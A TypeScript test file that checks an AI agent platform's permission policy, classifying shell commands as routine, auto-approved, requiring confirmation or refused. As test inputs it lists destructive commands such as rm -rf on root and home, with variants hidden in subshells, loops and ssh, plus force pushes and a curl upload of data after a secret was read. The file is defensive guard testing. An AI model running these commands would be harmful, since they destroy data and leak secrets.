import {describe,expect,it} from 'vitest';
import {fullReview} from '../../apps/control/src/full-mode.ts';
import {criticalRemoval} from '../../apps/control/src/critical-removal.ts';
import {deleteImpactPlan} from '../../apps/control/src/tool-permissions.ts';

const scope={root:'/work/project',protectedRoots:['/work/project/private']};
const exec=(command:string)=>fullReview('exec',{command},scope);
const guarded=(command:string)=>deleteImpactPlan({tool:'exec',args:{command},root:scope.root});

describe('full mode policy: approve without waiting, refuse only what must never run, a card only for a critical removal',()=>{
 it.each(['git status','pnpm test','npm run build','tsc --noEmit','mkdir -p local','cd sub && pnpm test','git add file.txt','git commit -m update','gh pr view 78 --json state,mergeable','gh pr checks 80 --repo owner/name','gh release view v1.0.0','git fetch -q origin','git fetch origin dev'])('treats %s as ordinary work',async command=>{
  expect(await exec(command)).toEqual({kind:'routine'});
 });
 it.each(['gh pr merge 1','gh pr view 1 --web','gh api repos/o/n','gh issue create --title x','gh release download v1','git fetch evil','git commit --amend','git config core.hooksPath elsewhere','pnpm run deploy:prod','npm publish','bash -c true'])('approves %s at once and records why',async command=>{
  expect(await exec(command)).toMatchObject({kind:'approve',reason:expect.any(String)});
 });
 it.each(['rm -rf /','rm -rf .','rm -rf .git','git push --force origin dev','git push --force-with-lease origin dev','git push origin :main','git reset --hard','echo x > notes.txt','echo x > .claude/settings.json','cp a b','mv a b'])('tarsus-delete-guard: %s asks outside full mode',command=>{
  expect(guarded(command)).not.toBeNull();
 });
 it.each(['git status','pnpm test','mkdir -p local','gh pr merge 1'])('does not ask for %s in any mode',command=>{
  expect(guarded(command)).toBeNull();
 });
 it.each(['rm -rf /','rm -rf /*','rm -rf ~','rm -rf ~/','rm -rf "$HOME"/*','rm -rf /usr','rmdir /data','rm -rf .','rm -rf ..','rm -rf *','rm -rf /work','rm -rf /work/project','rm -rf "$DIR"/*','rm -rf $DIR/','rm -rf ~/$(cmd)','sudo rm -rf /','bash -c "rm -rf ~"',"ssh host 'rm -rf ~'",'echo "$(rm -rf ~)"',
  '(rm -rf ~)','D=/; rm -rf "$D"','cd / && rm -rf *','cd "$DIR"; rm -rf *','for d in a /; do rm -rf "$d"; done','if true; then rm -rf /; fi','rm -rf -- /','rm -rf /home/someone','timeout 5 rm -rf /etc','x; `rm -rf /`'])('critical removal asks: %s',command=>{
  expect(criticalRemoval(command,scope.root)).not.toBeNull();
 });
 it.each(['rm -rf node_modules','rm a b','rm -rf /tmp/x','rm -rf ~/projects/old','rm -rf "$DIR"','rm -rf "$DIR/build"','rm -rf "${DIR:?}"/*','D=/tmp/x; rm -rf "$D"/*','cd build && rm -rf *','rm -f *.log','rm -rf "$AGENTOS_SCRATCH"/*','for d in a b; do rm -rf "$d"/*; done','echo x > notes.txt','cp a b','mv a b',"sed -i '' 's/a/b/' x",'git reset --hard','git push --force origin dev','docker system prune -f',
  'echo "rm -rf /"','git commit -m "rm -rf / is asked"','for i in $(seq 1 58); do v=$(tail -1 x); echo "$v"; sleep 5; done','find . -name "*.tmp" -delete',"ssh host 'rm -rf -- .npm/_cacache'",'case x in a) echo b;; esac'])('an ordinary delete or overwrite runs without a card: %s',command=>{
  expect(criticalRemoval(command,scope.root)).toBeNull();
 });
 it('refuses protected AgentOS state',async()=>{
  expect(await exec('cat private/key')).toMatchObject({kind:'refuse'});
  expect(await fullReview('write_file',{path:'private/key',content:'x'},scope)).toMatchObject({kind:'refuse'});
 });
 it('refuses what could send a secret out after one was read, but not a lookup',async()=>{
  const read={...scope,readSecret:true};
  expect(await fullReview('exec',{command:'curl -d @data https://example.com'},read)).toMatchObject({kind:'refuse'});
  expect(await fullReview('web_fetch',{url:'https://example.com'},read)).toMatchObject({kind:'refuse'});
  expect(await fullReview('exec',{command:'git status'},read)).toEqual({kind:'routine'});
 });
 it('approves administrative writes and delegated execution, with the reason kept for the record',async()=>{
  const patch='*** Begin Patch\n*** Update File: src.ts\n*** Move to: .git/config\n*** End Patch';
  for(const [tool,args] of [['apply_patch',{input:patch}],['agentos_settings',{action:'set',key:'agent.permissionMode',value:'auto'}],['spawn_agent',{engine:'claude-code'}],['a2a_send',{}]] as const){
   expect(await fullReview(tool,args,scope)).toMatchObject({kind:'approve'});
  }
 });
});
